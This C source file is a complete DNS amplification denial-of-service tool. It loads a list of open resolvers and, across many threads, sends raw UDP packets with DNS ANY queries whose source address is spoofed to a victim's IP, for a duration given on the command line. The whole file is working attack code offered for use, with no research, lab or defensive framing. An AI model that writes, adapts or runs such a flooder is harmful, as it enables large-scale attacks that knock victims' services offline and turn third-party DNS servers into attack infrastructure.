#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <pthread.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/ip.h>
#include <netinet/udp.h>
#include <arpa/inet.h>
#include <time.h>
#include <errno.h>

#define MAX_PACKET_SIZE 8192
#define PACKETS_PER_RESOLVER 25

static uint32_t Q[4096], c = 362436;

struct list {
    struct sockaddr_in data;
    char domain[512];
    int line;
    struct list *next;
    struct list *prev;
};

struct list *head = NULL;

struct thread_data {
    int thread_id;
    struct list *list_node;
    struct sockaddr_in sin;
    int port;
};

struct DNS_HEADER {
    unsigned short id; // identification number

    unsigned char rd :1; // recursion desired
    unsigned char tc :1; // truncated message
    unsigned char aa :1; // authoritative answer
    unsigned char opcode :4; // purpose of message
    unsigned char qr :1; // query/response flag

    unsigned char rcode :4; // response code
    unsigned char cd :1; // checking disabled
    unsigned char ad :1; // authenticated data
    unsigned char z :1; // reserved
    unsigned char ra :1; // recursion available

    unsigned short q_count; // number of question entries
    unsigned short ans_count; // number of answer entries
    unsigned short auth_count; // number of authority entries
    unsigned short add_count; // number of resource entries
};

struct QUESTION {
    unsigned short qtype;
    unsigned short qclass;
};

void ChangetoDnsNameFormat(unsigned char* dns, unsigned char* host) {
    int lock = 0 , i;
    strcat((char*)host,".");
    for(i = 0 ; i < strlen((char*)host) ; i++) {
        if(host[i]=='.') {
            *dns++ = i-lock;
            for(;lock<i;lock++) {
                *dns++=host[lock];
            }
            lock++;
        }
    }
    *dns++='\0';
}

void init_rand(uint32_t x) {
    int i;
    Q[0] = x;
    Q[1] = x + 0x9e3779b9;
    Q[2] = x + 0x9e3779b9 + 0x9e3779b9;
    for (i = 3; i < 4096; i++)
        Q[i] = Q[i - 3] ^ Q[i - 2] ^ 0x9e3779b9 ^ i;
}

uint32_t rand_cmwc(void) {
    uint64_t t, a = 18782LL;
    static uint32_t i = 4095;
    uint32_t x, r = 0xfffffffe;
    i = (i + 1) & 4095;
    t = a * Q[i] + c;
    c = (t >> 32);
    x = t + c;
    if (x < c) {
        x++;
        c++;
    }
    return (Q[i] = r - x);
}

unsigned short csum (unsigned short *buf, int nwords) {
    unsigned long sum;
    for (sum = 0; nwords > 0; nwords--)
        sum += *buf++;
    sum = (sum >> 16) + (sum & 0xffff);
    sum += (sum >> 16);
    return (unsigned short)(~sum);
}

void ParseResolverLine(char *strLine, int iLine) {
    char caIP[32] = "";
    char caDNS[512] = "";
    sscanf(strLine, "%31s %511s", caIP, caDNS);
    if(head == NULL) {
        head = (struct list *)malloc(sizeof(struct list));
        if (!head) {
            fprintf(stderr, "Memory allocation failed\n");
            exit(1);
        }
        memset(head, 0, sizeof(struct list));
        head->data.sin_addr.s_addr=inet_addr(caIP);
        head->data.sin_port=htons(53);
        strncpy(head->domain, caDNS, sizeof(head->domain) - 1);
        head->line = iLine;
        head->next = head;
        head->prev = head;
    } else {
        struct list *new_node = (struct list *)malloc(sizeof(struct list));
        if (!new_node) {
            fprintf(stderr, "Memory allocation failed\n");
            exit(1);
        }
        memset(new_node, 0, sizeof(struct list));
        new_node->data.sin_addr.s_addr=inet_addr(caIP);
        new_node->data.sin_port=htons(53);
        strncpy(new_node->domain, caDNS, sizeof(new_node->domain) -1);
        new_node->line = iLine;

        new_node->next = head->next;
        new_node->prev = head;
        head->next->prev = new_node;
        head->next = new_node;
    }
}

void *flood(void *par1) {
    struct thread_data *td = (struct thread_data *)par1;
    fprintf(stdout, "Thread %d started\n", td->thread_id);
    char strPacket[MAX_PACKET_SIZE];
    struct sockaddr_in sin = td->sin;
    struct list *list_node = td->list_node;
    int iPort = td->port;
    int s = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
    if(s < 0) {
        fprintf(stderr, "Could not open raw socket. You need to be root!\n");
        pthread_exit(NULL);
    }
    init_rand(time(NULL));
    memset(strPacket, 0, MAX_PACKET_SIZE);

    struct iphdr *iph = (struct iphdr *) &strPacket;
    iph->ihl = 5;
    iph->version = 4;
    iph->tos = 0;
    iph->id = htons(54321);
    iph->frag_off = 0;
    iph->ttl = 64; // Use constant 64 directly, no MACRO
    iph->protocol = IPPROTO_UDP;

    int j = 0;

    while(1) {
        if(j==2){
            usleep(100);
            j=0;
        }
        list_node = list_node->next;
        int iAdditionalSize = 0;

        unsigned char *qname = (unsigned char*) &strPacket[sizeof(struct iphdr) + sizeof(struct udphdr) + sizeof(struct DNS_HEADER) + iAdditionalSize];
        char strDomain[512];
        strcpy(strDomain, list_node->domain);
        ChangetoDnsNameFormat(qname, strDomain);
        iAdditionalSize += strlen((char*)qname) + 1;

        struct QUESTION *qinfo = (struct QUESTION*)(&strPacket[sizeof(struct iphdr) + sizeof(struct udphdr) + sizeof(struct DNS_HEADER) + iAdditionalSize]);
        qinfo->qtype = htons(255); // ANY query
        qinfo->qclass = htons(1);  // internet class
        iAdditionalSize += sizeof(struct QUESTION);

        struct udphdr *udph = (struct udphdr *)&strPacket[sizeof(struct iphdr)];
        udph->source = htons(iPort);
        udph->dest = htons(53);
        udph->len = htons(sizeof(struct udphdr) + sizeof(struct DNS_HEADER) + iAdditionalSize);
        udph->check = 0;

        struct DNS_HEADER *dns  = (struct DNS_HEADER *)&strPacket[sizeof(struct iphdr) + sizeof(struct udphdr)];
        dns->id = (unsigned short) htons(rand_cmwc());
        dns->qr = 0;
        dns->opcode = 0;
        dns->aa = 0;
        dns->tc = 0;
        dns->rd = 1;
        dns->ra = 0;
        dns->z = 0;
        dns->ad = 0;
        dns->cd = 0;
        dns->rcode = 0;
        dns->q_count = htons(1);
        dns->ans_count = 0;
        dns->auth_count = 0;
        dns->add_count = 0;

        iph->saddr = sin.sin_addr.s_addr;
        iph->daddr = list_node->data.sin_addr.s_addr;
        iph->tot_len = htons(sizeof(struct iphdr) + ntohs(udph->len));
        iph->check = 0;
        iph->check = csum((unsigned short *)strPacket, iph->ihl << 2);

        for(int i = 0; i < PACKETS_PER_RESOLVER; i++) {
            sendto(s, strPacket, ntohs(iph->tot_len), 0, (struct sockaddr*)&list_node->data, sizeof(list_node->data));
        }
        j++;
    }

    close(s);
    pthread_exit(NULL);
}

int main(int argc, char *argv[]) {
    if(argc < 6) {
        fprintf(stderr, "Usage: %s <victim_ip> <victim_port> <reflection_file> <threads> <time>\n", argv[0]);
        return 1;
    }

    head = NULL;
    FILE *list_fd = fopen(argv[3], "r");
    if(!list_fd) {
        perror("Failed to open reflection file");
        return 1;
    }

    char strLine[512];
    int line_num = 0;
    while(fgets(strLine, sizeof(strLine), list_fd) != NULL) {
        ParseResolverLine(strLine, line_num);
        line_num++;
    }
    fclose(list_fd);

    if(head == NULL) {
        fprintf(stderr, "Reflection list is empty or malformed.\n");
        return 1;
    }

    int num_threads = atoi(argv[4]);
    int victim_port = atoi(argv[2]);

    struct sockaddr_in sin;
    sin.sin_family = AF_INET;
    sin.sin_port = htons(0);
    sin.sin_addr.s_addr = inet_addr(argv[1]);

    pthread_t *threads = malloc(sizeof(pthread_t) * num_threads);
    struct thread_data *td = malloc(sizeof(struct thread_data) * num_threads);
    if(!threads || !td) {
        fprintf(stderr, "Memory allocation failed\n");
        return 1;
    }

    struct list *current_node = head;

    printf("Target victim IP: %s port: %d\n", argv[1], victim_port);
    printf("Starting flood with %d threads...\n", num_threads);

    for(int i = 0; i < num_threads; i++) {
        td[i].thread_id = i;
        td[i].sin = sin;
        td[i].list_node = current_node;
        td[i].port = victim_port;
        pthread_create(&threads[i], NULL, flood, &td[i]);
    }

    int seconds = atoi(argv[5]);
    sleep(seconds);

    printf("Flood time expired. Exiting.\n");

    free(threads);
    free(td);

    return 0;
}